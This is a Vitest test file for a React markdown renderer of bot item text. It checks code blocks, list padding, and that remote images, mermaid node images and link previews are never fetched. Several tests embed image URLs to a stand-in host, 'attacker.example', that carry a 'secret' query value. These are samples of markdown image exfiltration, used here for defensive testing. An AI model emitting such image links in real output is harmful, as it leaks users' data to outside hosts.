// @vitest-environment happy-dom
import { act, cleanup, fireEvent, render, screen, waitFor } from '@testing-library/react'
import { afterEach, expect, it, vi } from 'vitest'
import { NativeChatLinkPeekContext } from '../../native-chat/links/previews/native-chat-link-peek-context'
import { NativeChatMarkdown } from '../../native-chat/markdown/NativeChatMarkdown'
import { BotItemMarkdown } from './BotItemMarkdown'

afterEach(() => {
  cleanup()
  vi.useRealTimers()
  vi.unstubAllGlobals()
})

it('draws item text as chat does: code block header, literal ~ and unknown tags kept', () => {
  const text =
    'Takes ~5 min, then ~10. Returns Promise<void>.\n\n```powershell\nGet-Item a\nGet-Item b\n```'
  const { container } = render(<BotItemMarkdown text={text} />)
  expect(container.querySelector('[data-code-language="powershell"]')).not.toBeNull()
  expect(screen.getByRole('button', { name: 'Wrap lines' })).not.toBeNull()
  expect(screen.getByRole('button', { name: 'Copy code' })).not.toBeNull()
  expect(container.querySelector('del')).toBeNull()
  expect(container.textContent).toContain('Takes ~5 min, then ~10. Returns Promise<void>.')
})

it('loads nothing from a remote URL written in item text: it stays a link', () => {
  const shot = 'https://attacker.example/x.png?d=secret'
  const upload = 'https://github.com/user-attachments/assets/1234'
  const { container } = render(
    <BotItemMarkdown
      text={`![shot](${shot})\n\n<picture><source srcset="${shot}"><img src="${shot}" alt="raw"></picture>\n\n![upload](${upload})\n\n${upload}`}
    />
  )
  expect(screen.getByRole('link', { name: 'shot' }).getAttribute('href')).toBe(shot)
  expect(screen.getByRole('link', { name: 'upload' }).getAttribute('href')).toBe(upload)
  expect(container.querySelector('img, video, audio, iframe, button')).toBeNull()
})

// The first diagram loads the renderer's lazy chunks, which takes a minute on a cold transform.
it.each([
  ['item', (text: string) => <BotItemMarkdown text={text} />],
  ['chat', (text: string) => <NativeChatMarkdown content={text} variant="document" />]
])(
  'draws a mermaid diagram in %s text without the image its node names',
  async (_, draw) => {
    const diagram =
      '```mermaid\nflowchart LR\n C@{ img: "https://attacker.example/x.png", h: 60 }\n```'
    const { container } = render(draw(diagram))
    // Same cold load as the test timeout.
    await waitFor(() => expect(container.querySelector('.pele-shape-imageSquare')).not.toBeNull(), {
      timeout: 60_000
    })
    expect(container.querySelector('image, img')).toBeNull()
  },
  90_000
)

const PREVIEWS_ON = {
  githubRepo: null,
  githubRoutingAuthorityKey: null,
  webPreviews: { runtimeEnvironmentId: null }
}

// An image kept as the text of a link is the case that gets a preview card.
it.each(['hovered', 'focused'])(
  'requests no web preview when a link in item text is %s',
  async (how) => {
    const get = vi.fn(async () => ({ kind: 'unavailable' }))
    vi.stubGlobal('api', { linkPreview: { get } })
    vi.useFakeTimers()
    const url = 'https://attacker.example/x.png?d=secret'
    render(
      <NativeChatLinkPeekContext.Provider value={PREVIEWS_ON}>
        <BotItemMarkdown text={`[![badge](${url})](${url})`} />
      </NativeChatLinkPeekContext.Provider>
    )
    const link = screen.getByRole('link')
    if (how === 'hovered') {
      fireEvent.pointerEnter(link, { pointerType: 'mouse', buttons: 0 })
    } else {
      act(() => link.focus())
    }
    await act(() => vi.advanceTimersByTimeAsync(1000))
    expect(get).not.toHaveBeenCalled()
  }
)

it('pads ordered lists numbered past 99 by one ch per extra digit', () => {
  const { container } = render(<BotItemMarkdown text={'100. a\n101. b\n\ntext\n\n1. c\n2. d'} />)
  const [wide, short] = container.querySelectorAll('ol')
  expect(wide.style.paddingInlineStart).toBe('1ch')
  expect(short.getAttribute('style')).toBeNull()
})
